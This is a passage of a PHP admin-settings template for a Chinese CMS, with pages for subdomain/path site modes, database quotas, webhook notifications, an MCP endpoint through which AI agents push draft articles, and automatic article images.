              <label class="dk-mode-opt" id="dkModeOptPath" style="display:flex;gap:10px;align-items:flex-start;flex:1 1 300px;max-width:420px;padding:14px 16px;border:2px solid #e2e8f0;border-radius:12px;background:#f8fafc;cursor:pointer">
                <input type="radio" name="wildcard_mode" value="path" <?php echo $wcMode === 'path' ? 'checked' : ''; ?> onchange="dkModeHint()" style="margin-top:3px">
                <span style="font-weight:600;color:#334155;line-height:1.7">
                  <b style="font-size:15px">路径模式</b><span class="badge publish" style="margin-left:8px">默认推荐</span><br>
                  <span class="muted" style="font-weight:400">分站地址：<code><?php echo h(rtrim(cms_config_base_url(), '/')); ?>/<?php echo h($wcSample); ?>/</code><br>无需任何解析配置，开箱即用</span>
                </span>
              </label>
              <label class="dk-mode-opt" id="dkModeOptWild" style="display:flex;gap:10px;align-items:flex-start;flex:1 1 300px;max-width:420px;padding:14px 16px;border:2px solid #e2e8f0;border-radius:12px;background:#f8fafc;cursor:pointer">
                <input type="radio" name="wildcard_mode" value="wild" <?php echo $wcMode === 'wild' ? 'checked' : ''; ?> onchange="dkModeHint()" style="margin-top:3px">
                <span style="font-weight:600;color:#334155;line-height:1.7">
                  <b style="font-size:15px">泛域名模式</b><br>
                  <span class="muted" style="font-weight:400">分站地址：<code>https://<?php echo h($wcSample); ?>.<?php echo h($wcRoot); ?>/</code><br>需先做 <code>*.<span id="dkModeRootTxt"><?php echo h($wcRoot); ?></span></code> 泛解析 + 主机绑定泛域名</span>
                </span>
              </label>
            </div>
          </div>
          <div class="field" id="dkModeRootField" style="max-width:420px"><label class="f">泛域名根域（仅「泛域名模式」需要；留空自动取主站域名）</label>
            <input type="text" name="wildcard_root" value="<?php echo h($wcRootInput); ?>" placeholder="如 vdouke.com（填 www.vdouk.cn 也可以，会自动去掉 www）" oninput="dkModeHint()">
          </div>
          <div class="hint" style="margin-bottom:10px">
            当前生效模式：<b><?php echo $wcMode === 'wild' ? '泛域名模式' : '路径模式'; ?></b> ｜ 根域：<code><?php echo h($wcRoot); ?></code>
            <span id="dkModeSwitch" style="display:block;margin:6px 0;font-weight:600;color:#2563eb"></span>
            两种模式的分站链接长这样（以路径名 <code><?php echo h($wcSample); ?></code> 为例）：<br>
            ・路径模式：<code><?php echo h(rtrim(cms_config_base_url(), '/')); ?>/<?php echo h($wcSample); ?>/</code> ｜ 文章 <code><?php echo h(rtrim(cms_config_base_url(), '/')); ?>/<?php echo h($wcSample); ?>/news/1.html</code><br>
            ・泛域名模式：<code>https://<?php echo h($wcSample); ?>.<?php echo h($wcRoot); ?>/</code> ｜ 文章 <code>https://<?php echo h($wcSample); ?>.<?php echo h($wcRoot); ?>/news/1.html</code>（需先做 <code>*.<span><?php echo h($wcRoot); ?></span></code> 泛解析 + 主机绑定）<br>
            切换后分站链接、canonical、sitemap 会全站自动跟随，旧链接自动 301 到当前模式；两种模式随时可互相切换。
          </div>
          <button class="btn btn-primary" name="save_settings" value="1">保存设置</button>
          <script>
            // v2026.09.19：模式二选一的即时提示与高亮（未保存前也能看清将要切换成哪种模式）
            function dkModeHint() {
              var r = document.querySelector('input[name=wildcard_mode]:checked');
              var m = r ? r.value : 'path';
              var rootEl = document.querySelector('input[name=wildcard_root]');
              var root = rootEl ? (rootEl.value || '').trim() : '';
              var effRoot = root || '<?php echo h($wcRoot); ?>';
              var txt = document.getElementById('dkModeRootTxt');
              if (txt) txt.textContent = effRoot;
              var box = document.getElementById('dkModeSwitch');
              if (box) {
                if (m === 'wild') {
                  box.innerHTML = '保存后将切换为 <b>泛域名模式</b>（根域：<code>' + effRoot + '</code>）'
                    + '<div style="color:#b45309;font-weight:600;margin-top:4px">⚠ 请先确认已在域名服务商配置 <code>*.' + effRoot + '</code> 泛解析、并在主机上绑定泛域名，否则分站子域会打不开。</div>';
                } else {
                  box.innerHTML = '保存后将切换为 <b>路径模式</b>（无需任何解析配置，可随时再切回泛域名模式）。';
                }
              }
              var o1 = document.getElementById('dkModeOptPath'), o2 = document.getElementById('dkModeOptWild');
              if (o1) { o1.style.borderColor = (m === 'path') ? '#2563eb' : '#e2e8f0'; o1.style.background = (m === 'path') ? '#eff6ff' : '#f8fafc'; }
              if (o2) { o2.style.borderColor = (m === 'wild') ? '#2563eb' : '#e2e8f0'; o2.style.background = (m === 'wild') ? '#eff6ff' : '#f8fafc'; }
              // 根域输入框只在「泛域名模式」下显示，路径模式不需要（避免误导客户以为必填）
              var rf = document.getElementById('dkModeRootField');
              if (rf) rf.style.display = (m === 'wild') ? '' : 'none';
            }
            dkModeHint();
          </script>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'settings-prod'): ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">产品参数预设已保存。</div><?php endif; ?>
      <div class="card">
        <h3>产品参数预设（全局）</h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="sys">
          <input type="hidden" name="prod_form" value="1">
          <input type="hidden" name="settings_page" value="settings-prod">
          <div style="margin-top:6px">
            <label class="f" style="display:block;margin-bottom:8px">常用参数名 + 价格单位（每行一个，所有产品的编辑页共用为下拉候选；仍可自由输入自定义值）</label>
            <div class="grid2">
              <div class="field"><label class="f">常用参数名</label>
                <textarea name="product_param_names" rows="7" placeholder="材质&#10;型号&#10;口径&#10;压力"><?php echo h(implode("\n", cms_product_param_names())); ?></textarea>
                <div class="hint">产品编辑页「规格参数」的参数名候选。</div></div>
              <div class="field"><label class="f">常用价格单位 / 货币</label>
                <textarea name="product_units" rows="7" placeholder="元&#10;万元&#10;美元&#10;件&#10;台&#10;平方米"><?php echo h(implode("\n", cms_product_units())); ?></textarea>
                <div class="hint">产品编辑页「价格单位」的候选。可填<b>货币</b>（元、万元、美元、$ 等，前台显示「1280 元」）或<b>计价单位</b>（件、台、㎡ 等，前台显示「￥1280/件」）。</div></div>
            </div>
          </div>
          <button class="btn btn-primary" name="save_settings" value="1">保存设置</button>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'settings-db'): ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">数据库配额已保存。</div><?php endif; ?>
      <div class="card">
        <h3>数据库配额（后台首页「存储与数据库占用」卡片的数据源）</h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="sys">
          <input type="hidden" name="db_form" value="1">
          <input type="hidden" name="settings_page" value="settings-db">
          <div class="field"><label class="f">数据库配额（MB，填主机商给 MySQL 分配的容量上限；如 100 表示 100MB。留空则由系统按实际占用展示，不显示总容量/剩余）</label>
            <input type="number" name="db_quota_mb" min="0" step="0.01" value="<?php echo h(cms_setting('db_quota_mb', '')); ?>" placeholder="如：100">
            <div class="hint">本机数据库为独立配额，PHP 无法自动读取其容量上限（该数字只在主机商控制面板显示）。在此填写后，后台首页「存储与数据库占用」卡片会自动核算 <b>总容量 / 占用 / 剩余</b>。</div></div>
          <hr style="border:0;border-top:1px solid #e5e7eb;margin:14px 0">
          <h3 style="margin:0 0 8px">访问日志精简（防止数据库再次写满）</h3>
          <div class="field"><label class="f">明细保留天数</label>
            <input type="number" name="crawler_keep_days" min="1" max="90" value="<?php echo h(cms_setting('crawler_keep_days', '7')); ?>">
            <div class="hint">默认 7 天。每天自动清理一次：更早的明细按类型汇总进「累计」次数后删除，后台只展示近 N 天明细，不再逐条显示历史记录。</div></div>
          <div class="field"><label class="f">访客抽样率（1/N）</label>
            <input type="number" name="crawler_sample_rate" min="1" max="100" value="<?php echo h(cms_setting('crawler_sample_rate', '10')); ?>">
            <div class="hint">默认 10，即普通访客每 10 次记录 1 次；搜索引擎蜘蛛与 AI 抓取始终全量记录。填 1 表示不抽样。</div></div>
          <div class="field"><label class="f">日志表容量上限（MB）</label>
            <input type="number" name="crawler_max_mb" min="5" max="500" value="<?php echo h(cms_setting('crawler_max_mb', '25')); ?>">
            <div class="hint">默认 25 MB。超过时先把明细数汇总进累计，再 TRUNCATE 立即释放磁盘空间（普通 DELETE 不归还 InnoDB 空间）。</div></div>
          <button class="btn btn-primary" name="save_settings" value="1">保存设置</button>
        </form>
      </div>
      <?php endif; ?>

    <?php if ($page === 'settings-wh'): // v2026.10.15：Webhook 机器人通知（询盘/投诉推送） ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">Webhook 机器人已保存。</div><?php endif; ?>
      <?php if (isset($_GET['delsaved'])): ?><div class="alert-ok">Webhook 机器人已删除。</div><?php endif; ?>
      <?php if (isset($_GET['qsaved'])): ?><div class="alert-ok">容量告警设置已保存。</div><?php endif; ?>
      <?php if ($whFlash !== ''): ?><?php echo $whFlashOk
        ? '<div class="alert-ok">' . h($whFlash) . '</div>'
        : '<div style="background:#fef2f2;border:1px solid #fecaca;color:#b91c1c;border-radius:10px;padding:11px 16px;margin-bottom:16px;font-size:14px;word-break:break-all">' . h($whFlash) . '</div>'; ?><?php endif; ?>
      <?php if (!$whLibOk): ?>
        <div style="background:#fef2f2;border:1px solid #fecaca;color:#b91c1c;border-radius:10px;padding:11px 16px;margin-bottom:16px;font-size:14px">缺少 webhook_lib.php 文件，请把该文件上传到站点根目录后刷新。</div>
      <?php else: ?>
      <?php
        $whTypes = dk_wh_types();
        $whEvNames = dk_wh_event_names();
        $whList = dk_wh_list();
        $whEdit = isset($_GET['edit']) ? dk_wh_get(intval($_GET['edit'])) : null;
        $whEditEvs = $whEdit ? (@json_decode((string)($whEdit['events'] ?? ''), true) ?: []) : [];
      ?>
      <div class="card">
        <h3>Webhook 机器人通知</h3>
        <div class="hint" style="margin-bottom:10px">客户在前台提交<b>询盘</b>或<b>投诉 / 举报</b>时，系统会把内容实时推送到这里配置的群机器人（企业微信 / 飞书 / 钉钉 / 自定义），无需登录后台即可第一时间看到线索。此外还支持<b>素材库 / 磁盘 / 数据库容量告警</b>：占用达到阈值时推送提醒（阈值与冷却在下方各卡片中设置）。可配置多个机器人，各自勾选要接收的事件。</div>
        <table class="dk-fit"><thead><tr><th>ID</th><th>名称</th><th>类型</th><th>地址</th><th>订阅事件</th><th>状态</th><th>操作</th></tr></thead><tbody>
        <?php if (!$whList): ?>
          <tr><td colspan="7" style="text-align:center;color:#94a3b8;padding:18px">还没有配置机器人，用下方表单添加第一个。</td></tr>
        <?php else: foreach ($whList as $whW): ?>
          <tr>
            <td><?php echo intval($whW['id']); ?></td>
            <td><?php echo h($whW['name'] !== '' ? $whW['name'] : ('机器人 #' . $whW['id'])); ?></td>
            <td><?php echo h($whTypes[$whW['type']] ?? $whW['type']); ?></td>
            <td style="max-width:280px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap" title="<?php echo h($whW['url']); ?>"><?php echo h($whW['url']); ?></td>
            <td><?php
              $__wev = @json_decode((string)($whW['events'] ?? ''), true);
              $__on = [];
              foreach ($whEvNames as $wek => $wen) { if (!is_array($__wev) || !empty($__wev[$wek])) $__on[] = $wen; }
              echo h(implode('、', $__on));
            ?></td>
            <td><?php echo !empty($whW['enabled']) ? '<span style="color:#16a34a;font-weight:600">启用</span>' : '<span style="color:#94a3b8">停用</span>'; ?></td>
            <td style="white-space:nowrap">
              <a class="btn btn-line btn-sm" href="admin.php?page=settings-wh&amp;edit=<?php echo intval($whW['id']); ?>">编辑</a>
              <a class="btn btn-line btn-sm" href="admin.php?page=settings-wh&amp;wh_test=<?php echo intval($whW['id']); ?>&amp;csrf=<?php echo csrf_token(); ?>">测试</a>
              <a class="btn btn-line btn-sm" style="color:#dc2626" onclick="return confirm('确定删除该 Webhook 机器人？')" href="admin.php?page=settings-wh&amp;wh_del=<?php echo intval($whW['id']); ?>&amp;csrf=<?php echo csrf_token(); ?>">删除</a>
            </td>
          </tr>
        <?php endforeach; endif; ?>
        </tbody></table>
      </div>
      <div class="card">
        <h3><?php echo $whEdit ? '编辑机器人 #' . intval($whEdit['id']) : '添加机器人'; ?></h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="wh_id" value="<?php echo intval($whEdit['id'] ?? 0); ?>">
          <div class="grid2">
            <div class="field"><label class="f">名称（备注用）</label>
              <input type="text" name="wh_name" value="<?php echo h($whEdit['name'] ?? ''); ?>" placeholder="如：销售群机器人"></div>
            <div class="field"><label class="f">类型</label>
              <select name="wh_type">
                <?php foreach ($whTypes as $wtK => $wtT): ?>
                  <option value="<?php echo h($wtK); ?>"<?php echo ($whEdit['type'] ?? 'wecom') === $wtK ? ' selected' : ''; ?>><?php echo h($wtT); ?></option>
                <?php endforeach; ?>
              </select></div>
          </div>
          <div class="field"><label class="f">Webhook 地址</label>
            <input type="text" name="wh_url" value="<?php echo h($whEdit['url'] ?? ''); ?>" placeholder="https://qyapi.weixin.qq.com/cgi-bin/webhook/send?key=xxxx">
            <div class="hint">企业微信 / 飞书 / 钉钉群里的「机器人 Webhook 地址」；自定义类型则填你自己的接收接口（POST JSON：event / title / text / time）。</div></div>
          <div class="field"><label class="f">钉钉加签密钥（SEC 开头，仅钉钉机器人需要，其它类型留空）</label>
            <input type="text" name="wh_secret" value="<?php echo h($whEdit['secret'] ?? ''); ?>" placeholder="SECxxxxxxxxxxxxxxxx"></div>
          <div class="field"><label class="f">订阅事件（不勾选任何事件 = 该机器人不接收任何通知）</label>
            <div style="display:flex;gap:18px;flex-wrap:wrap;margin-top:4px">
              <?php foreach ($whEvNames as $wek => $wen): ?>
                <label style="display:inline-flex;align-items:center;gap:6px;cursor:pointer">
                  <input type="checkbox" name="ev_<?php echo h($wek); ?>" value="1"<?php echo (!is_array($whEditEvs) || !empty($whEditEvs[$wek]) || !$whEdit) ? ' checked' : ''; ?>> <?php echo h($wen); ?>
                </label>
              <?php endforeach; ?>
            </div></div>
          <div class="field"><label style="display:inline-flex;align-items:center;gap:6px;cursor:pointer">
            <input type="checkbox" name="wh_enabled" value="1"<?php echo (!$whEdit || !empty($whEdit['enabled'])) ? ' checked' : ''; ?>> 启用该机器人</label></div>
          <button class="btn btn-primary" name="wh_save" value="1"><?php echo $whEdit ? '保存修改' : '添加机器人'; ?></button>
          <?php if ($whEdit): ?><a class="btn btn-line" href="admin.php?page=settings-wh">取消编辑</a><?php endif; ?>
        </form>
      </div>
      <div class="card">
        <h3>素材库容量告警</h3>
        <div class="hint" style="margin-bottom:10px">开启后，当素材库（图床）占用达到阈值，系统会通过上面订阅了「素材库容量告警」事件的机器人推送提醒（阈值与冷却可在此调整；也可在「素材库 → 素材列表」页查看实时占用）。</div>
        <?php
          $mqSnap = function_exists('dk_mat_quota_snapshot') ? dk_mat_quota_snapshot() : null;
          $mqTh = intval(cms_setting('mat_quota_threshold', '90'));
          $mqIv = intval(cms_setting('mat_quota_interval', '6'));
          if ($mqSnap):
        ?>
        <div style="margin-bottom:12px">
          <div style="display:flex;justify-content:space-between;font-size:13px;color:#475569;margin-bottom:4px">
            <span>当前占用：<?php echo $mqSnap['percent']; ?>%</span>
            <span><?php echo dk_mat_fmt_bytes($mqSnap['used']); ?> / <?php echo dk_mat_fmt_bytes($mqSnap['total']); ?>（<?php echo intval($mqSnap['count']); ?> 张）</span>
          </div>
          <div style="height:8px;background:#e2e8f0;border-radius:6px;overflow:hidden">
            <div style="height:100%;width:<?php echo min(100, floatval($mqSnap['percent'])); ?>%;background:<?php echo $mqSnap['percent'] >= $mqTh ? '#dc2626' : '#16a34a' ?>"></div>
          </div>
        </div>
        <?php endif; ?>
        <form method="post" style="display:flex;gap:16px;flex-wrap:wrap;align-items:flex-end">
          <?php echo csrf_field(); ?>
          <div class="field" style="margin:0"><label class="f">告警阈值（%）</label>
            <input type="number" name="mat_quota_threshold" value="<?php echo $mqTh; ?>" min="1" max="100" style="width:120px"></div>
          <div class="field" style="margin:0"><label class="f">冷却间隔（小时）</label>
            <input type="number" name="mat_quota_interval" value="<?php echo $mqIv; ?>" min="1" style="width:120px"></div>
          <button class="btn btn-primary" name="mat_quota_save" value="1">保存容量设置</button>
        </form>
      </div>
      <div class="card">
        <h3>磁盘与数据库容量告警</h3>
        <div class="hint" style="margin-bottom:10px">当磁盘空间或数据库占用达到阈值，系统会通过上面订阅了「磁盘容量告警 / 数据库容量告警」事件的机器人推送提醒。检查在后台概览页与每日维护时自动进行，冷却期内不重复推送；数据库总量取自「系统参数 → 数据库配额」中填写的容量。</div>
        <?php
          $spSnap = function_exists('dk_space_snapshot') ? dk_space_snapshot() : null;
          $dTh = intval(cms_setting('disk_quota_threshold', '90'));
          $dIv = intval(cms_setting('disk_quota_interval', '6'));
          $bTh = intval(cms_setting('db_quota_threshold', '90'));
          $bIv = intval(cms_setting('db_quota_interval', '6'));
          if ($spSnap):
        ?>
        <table style="width:100%;border-collapse:collapse;font-size:13px;margin-bottom:12px">
          <tr><td style="padding:6px 0;color:#64748b;width:120px">磁盘空间</td><td style="font-weight:600"><?php echo $spSnap['disk']['known'] ? ($spSnap['disk']['percent'] . '%　' . cms_fmt_b($spSnap['disk']['used']) . ' / ' . cms_fmt_b($spSnap['disk']['total'])) : '容量未知（主机未开放读取）'; ?></td></tr>
          <tr><td style="padding:6px 0;color:#64748b">数据库</td><td style="font-weight:600"><?php echo $spSnap['db']['known'] ? ($spSnap['db']['percent'] . '%　' . cms_fmt_b($spSnap['db']['used']) . ' / ' . cms_fmt_b($spSnap['db']['total']) . '（' . h($spSnap['db']['src']) . '）') : '未填写配额，可在「系统参数 → 数据库配额」填写'; ?></td></tr>
        </table>
        <?php endif; ?>
        <form method="post" style="display:flex;gap:16px;flex-wrap:wrap;align-items:flex-end">
          <?php echo csrf_field(); ?>
          <div class="field" style="margin:0"><label class="f">磁盘告警阈值（%）</label>
            <input type="number" name="disk_quota_threshold" value="<?php echo $dTh; ?>" min="1" max="100" style="width:130px"></div>
          <div class="field" style="margin:0"><label class="f">磁盘冷却（小时）</label>
            <input type="number" name="disk_quota_interval" value="<?php echo $dIv; ?>" min="1" style="width:130px"></div>
          <div class="field" style="margin:0"><label class="f">数据库告警阈值（%）</label>
            <input type="number" name="db_quota_threshold" value="<?php echo $bTh; ?>" min="1" max="100" style="width:130px"></div>
          <div class="field" style="margin:0"><label class="f">数据库冷却（小时）</label>
            <input type="number" name="db_quota_interval" value="<?php echo $bIv; ?>" min="1" style="width:130px"></div>
          <button class="btn btn-primary" name="quota_alert_save" value="1">保存容量告警设置</button>
        </form>
      </div>

      <?php endif; ?>
    <?php endif; ?>

      <?php if ($page === 'settings-mcp'): // v2026.11.01：AI 接口开放（MCP）——AI 文章直推本站栏目（免中转） ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">MCP 设置已保存。</div><?php endif; ?>
      <?php if (isset($_GET['key_new'])): ?><div class="alert-ok">已生成 MCP 专用 API Key，请在下方列表复制（建议只用于 MCP）。</div><?php endif; ?>
      <?php if (isset($_GET['key_del'])): ?><div class="alert-ok">该 API Key 已删除。</div><?php endif; ?>
      <?php if (isset($_GET['key_err'])): ?><div class="alert-err">API Key 生成失败，请检查数据库写入权限。</div><?php endif; ?>
      <?php if (isset($_GET['isaved'])): ?><div class="alert-ok">默认配图设置已保存。</div><?php endif; ?>
      <?php
        $mcpUrl = rtrim((string)cms_base_url(), '/') . '/mcp.php';
        $mcpDefCat = (string)cms_setting('mcp_default_category', '');
        $mcpSiteId = intval(cms_setting('mcp_site_id', '0'));
        if ($mcpSiteId <= 0) { try { $mcpSiteId = cms_main_site_id(); } catch (Exception $e) {} }
        $mcpStatus = (string)cms_setting('mcp_default_status', 'draft');
        $mcpCats = [];
        try {
          $scope = cms_scope_ids_by_id($mcpSiteId); if (!$scope) $scope = [$mcpSiteId];
          $st = $pdo->prepare('SELECT id,name,type FROM categories WHERE site_id IN (' . cms_scope_ph($scope) . ') ORDER BY sort_order, id');
          $st->execute($scope);
          foreach ($st->fetchAll() as $c) $mcpCats[] = $c;
        } catch (Exception $e) {}
        $mcpSites = [];
        try { $mcpSites = $pdo->query('SELECT id,name FROM sites ORDER BY id')->fetchAll(); } catch (Exception $e) {}
        $mcpStat = ['total' => 0, 'draft' => 0, 'publish' => 0, 'last' => ''];
        try {
          $scope = cms_scope_ids_by_id($mcpSiteId); if (!$scope) $scope = [$mcpSiteId];
          $st = $pdo->prepare("SELECT COUNT(*) c, SUM(status='draft') d, SUM(status='publish') p, MAX(created_at) la FROM articles WHERE site_id IN (" . cms_scope_ph($scope) . ") AND ext_id LIKE 'mcp-%'");
          $st->execute($scope); $row = $st->fetch();
          if ($row) $mcpStat = ['total' => intval($row['c']), 'draft' => intval($row['d']), 'publish' => intval($row['p']), 'last' => (string)($row['la'] ?? '')];
        } catch (Exception $e) {}
        $mcpKeys = [];
        try { $mcpKeys = $pdo->query('SELECT id,key_value,expires_at,status,created_at FROM api_keys ORDER BY id DESC LIMIT 20')->fetchAll(); } catch (Exception $e) {}
        $mcpCfgJson = json_encode(['mcpServers' => ['doukeai-cms' => ['url' => $mcpUrl . '?key=你的APIKey']]], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES | JSON_PRETTY_PRINT);
      ?>
      <div class="card">
        <h3>AI 接口开放</h3>
        <div class="hint" style="margin-bottom:10px">
          任何支持 MCP 的 AI Agent（CodeBuddy / WorkBuddy / Claude 等）配置下面的接口地址与 API Key 后，AI 写的文章会
          <b>直接写入本站文章列表的指定栏目</b>（栏目不存在会自动新建同名栏目），<b>不需要再经过兜客AI授权后台中转</b>。
          同名同内容的文章幂等——重复推送只更新不新增。<b>只入库、不发布</b>：发布请在本后台「文章 → 管理文章」里自行操作。
        </div>
        <div class="field"><label class="f">接口地址（MCP Streamable HTTP / JSON-RPC 2.0）</label>
          <input type="text" value="<?php echo h($mcpUrl); ?>" readonly onclick="this.select()">
          <div class="hint">完整地址 = 上面的地址 + <code>?key=你的APIKey</code>（或用请求头 <code>Authorization: Bearer 你的APIKey</code>）。</div></div>
        <div class="field"><label class="f">MCP 配置（复制给 AI Agent） <button type="button" class="btn btn-line btn-sm" style="margin-left:8px" onclick="dkCopyMcpCfg(this)">📋 一键复制</button></label>
          <textarea id="dkMcpCfg" readonly style="width:100%;height:104px;font-family:monospace;font-size:12px" onclick="this.select()"><?php echo h($mcpCfgJson); ?></textarea></div>
        <script>
        function dkCopyMcpCfg(btn){
          var txt=document.getElementById('dkMcpCfg').value, old=btn.innerHTML;
          function done(ok){btn.textContent=ok?'✓ 已复制':'复制失败';setTimeout(function(){btn.innerHTML=old;},1600);}
          if(navigator.clipboard&&navigator.clipboard.writeText){navigator.clipboard.writeText(txt).then(function(){done(true);}).catch(function(){dkCopyFallbackMcp(txt,done);});}
          else{dkCopyFallbackMcp(txt,done);}
        }
        function dkCopyFallbackMcp(t,done){
          try{var ta=document.createElement('textarea');ta.value=t;ta.style.cssText='position:fixed;opacity:0;left:0;top:0';document.body.appendChild(ta);ta.select();var ok=document.execCommand('copy');document.body.removeChild(ta);done(ok);}catch(e){done(false);}
        }
        </script>
        <div class="grid3">
          <div class="field"><label class="f">累计导入</label><input type="text" value="<?php echo intval($mcpStat['total']); ?> 篇" readonly></div>
          <div class="field"><label class="f">其中草稿 / 已发布</label><input type="text" value="<?php echo intval($mcpStat['draft']); ?> / <?php echo intval($mcpStat['publish']); ?>" readonly></div>
          <div class="field"><label class="f">最近导入时间</label><input type="text" value="<?php echo h($mcpStat['last'] !== '' ? $mcpStat['last'] : '—'); ?>" readonly></div>
        </div>
      </div>
      <div class="card">
        <h3>API Key（MCP 鉴权用）</h3>
        <div class="hint" style="margin-bottom:10px">MCP 端点用 API Key 鉴权。建议单独生成一个 MCP 专用 Key（出问题可随时删除，不影响插件现有对接）。</div>
        <table class="dk-fit"><thead><tr><th>ID</th><th>API Key</th><th>状态</th><th>创建时间</th><th>操作</th></tr></thead><tbody>
        <?php if (!$mcpKeys): ?>
          <tr><td colspan="5" style="text-align:center;color:#94a3b8;padding:18px">还没有 API Key，点下方按钮生成一个。</td></tr>
        <?php else: foreach ($mcpKeys as $mk): ?>
          <tr>
            <td><?php echo intval($mk['id']); ?></td>
            <td><input type="text" readonly value="<?php echo h($mk['key_value']); ?>" onclick="this.select()" style="font-family:monospace;font-size:12px;width:260px"></td>
            <td><?php echo intval($mk['status']) === 1 ? '<span style="color:#16a34a;font-weight:600">启用</span>' : '<span style="color:#94a3b8">停用</span>'; ?></td>
            <td><?php echo h((string)$mk['created_at']); ?></td>
            <td style="white-space:nowrap">
              <form method="post" style="display:inline"><?php echo csrf_field(); ?>
                <input type="hidden" name="mcp_key_id" value="<?php echo intval($mk['id']); ?>">
                <button class="btn btn-line btn-sm" style="color:#dc2626" name="mcp_key_del" value="1" onclick="return confirm('确定删除该 API Key？用它接入的 AI Agent 将无法再推送文章。')">删除</button>
              </form>
            </td>
          </tr>
        <?php endforeach; endif; ?>
        </tbody></table>
        <form method="post" style="margin-top:12px"><?php echo csrf_field(); ?>
          <button class="btn btn-primary" name="mcp_key_new" value="1">生成 MCP 专用 API Key</button>
        </form>
      </div>
      <div class="card" style="margin-bottom:16px">
        <h3>通用 Skill 包（skill 型 Agent）</h3>
        <div class="hint" style="margin-bottom:10px">把 Skill 包交给任何支持 MCP 的 AI Agent（CodeBuddy / WorkBuddy / Claude 等），即可一键接入「AI 接口」自动写文章。<a href="https://www.vdouk.cn/skill/doukeai-mcp-skill.zip" target="_blank" style="color:#2563eb;text-decoration:underline">⬇ 下载 Agent Skill 包</a> 与「会员用户中心 → AI接口」共用同一个通用包——端点以你给的 MCP 地址为准（插件中转 / 你的 CMS 皆可）。</div>
      </div>
      <div class="card">
        <h3>默认设置</h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="mcp_save" value="1">
          <div class="grid2">
            <div class="field"><label class="f">默认栏目（AI 未指定 category 时用这个；不存在会自动新建）</label>
              <input type="text" name="mcp_default_category" value="<?php echo h($mcpDefCat); ?>" placeholder="如：通用文章">
              <div class="hint">当前站点已有栏目：<?php echo $mcpCats ? h(implode('、', array_map(function ($c) { return $c['name']; }, $mcpCats))) : '（暂无）'; ?></div></div>
            <div class="field"><label class="f">文章默认状态</label>
              <select name="mcp_default_status">
                <option value="draft"<?php echo $mcpStatus === 'draft' ? ' selected' : ''; ?>>草稿（先进文章列表，人工确认后再发布）</option>
                <option value="publish"<?php echo $mcpStatus === 'publish' ? ' selected' : ''; ?>>直接发布</option>
              </select></div>
          </div>
          <div class="field"><label class="f">目标站点（AI 文章写入哪个站点）</label>
            <select name="mcp_site_id">
              <option value="0">主站（默认）</option>
              <?php foreach ($mcpSites as $ms): ?>
                <option value="<?php echo intval($ms['id']); ?>"<?php echo $mcpSiteId === intval($ms['id']) ? ' selected' : ''; ?>><?php echo h($ms['name']); ?></option>
              <?php endforeach; ?>
            </select></div>
          <button class="btn btn-primary" name="mcp_save" value="1">保存设置</button>
        </form>
      </div>
      <div class="card" style="margin-bottom:16px">
        <h3>默认配图（AI 推文自动插图）</h3>
        <?php
        $__amiStat = array('total'=>0, 'used'=>0, 'times'=>0);
        try {
            if (function_exists('cms_ami_table')) cms_ami_table($pdo);
            $__amiG = intval(cms_setting('mcp_img_group', '0'));
            if ($__amiG > 0) {
                $q1 = $pdo->prepare("SELECT COUNT(*) FROM materials WHERE group_id=? AND url<>''");
                $q1->execute([$__amiG]);
                $__amiStat['total'] = intval($q1->fetchColumn());
                $__amiStat['used'] = intval($pdo->query('SELECT COUNT(DISTINCT material_id) FROM cms_article_imgs WHERE material_id>0')->fetchColumn());
                $__amiStat['times'] = intval($pdo->query('SELECT COUNT(*) FROM cms_article_imgs')->fetchColumn());
            }
        } catch (Exception $e) {}
        ?>
        <div class="hint" style="margin-bottom:10px">插件 / MCP 推送的文章入库时，若正文不带图片，自动从所选素材分组取图、按段落均匀插入（每篇 N 张，分组图不足则有几张插几张；正文已带图不处理）。<b>优先挑从未用过、或最久没用过的素材</b>，不会总用最早那几张。分组图源 = 插件「素材库同步到CMS」+ 本站素材库上传。</div>
        <div class="hint" style="margin-bottom:10px;color:#2563eb">当前分组共 <?php echo $__amiStat['total']; ?> 张，已用过 <?php echo $__amiStat['used']; ?> 张（累计分配 <?php echo $__amiStat['times']; ?> 次）。同一篇文章重复推送仍沿用原来的图，不会产生重复文章；改分组 / 改每篇张数只对之后新推的文章生效。</div>
        <form method="post" style="display:flex;gap:16px;flex-wrap:wrap;align-items:flex-end">
          <?php echo csrf_field(); ?>
          <div class="field" style="margin:0"><label class="f">配图分组</label>
            <select name="mcp_img_group" style="width:240px">
              <option value="0"<?php echo intval(cms_setting('mcp_img_group', '0')) === 0 ? ' selected' : ''; ?>>不启用（保持纯文本）</option>
              <?php
                try {
                  $__curG = intval(cms_setting('mcp_img_group', '0'));
                  $stG = $pdo->query('SELECT g.id, g.name, (SELECT COUNT(*) FROM materials m WHERE m.group_id=g.id) c FROM material_groups g ORDER BY g.sort_order, g.id');
                  foreach ($stG->fetchAll() as $ig) {
                    echo '<option value="' . intval($ig['id']) . '"' . (intval($ig['id']) === $__curG ? ' selected' : '') . '>' . h($ig['name']) . '（' . intval($ig['c']) . ' 张）</option>';
                  }
                } catch (Exception $e) {}
              ?>
            </select></div>
          <div class="field" style="margin:0"><label class="f">每篇张数</label>
            <input type="number" name="mcp_img_count" value="<?php echo intval(cms_setting('mcp_img_count', '2')); ?>" min="1" max="10" style="width:90px"></div>
          <button class="btn btn-primary" name="mcp_img_save" value="1">保存设置</button>
        </form>
      </div>
      <?php endif; ?>

      <?php if ($page === 'settings-tuchuang'): // 2026-12-12：兜客图床接口地址 + 密钥，方便插件/客户端对接直接复制 ?>
      <?php if (isset($_GET['usaved'])): ?><div class="alert-ok">素材上传设置已保存。</div><?php endif; ?>
      <?php if (isset($_GET['key_new'])): ?><div class="alert-ok">已生成新的 API Key，请在下方列表复制（该 Key 同时可用于图床上传与 MCP 推文）。</div><?php endif; ?>
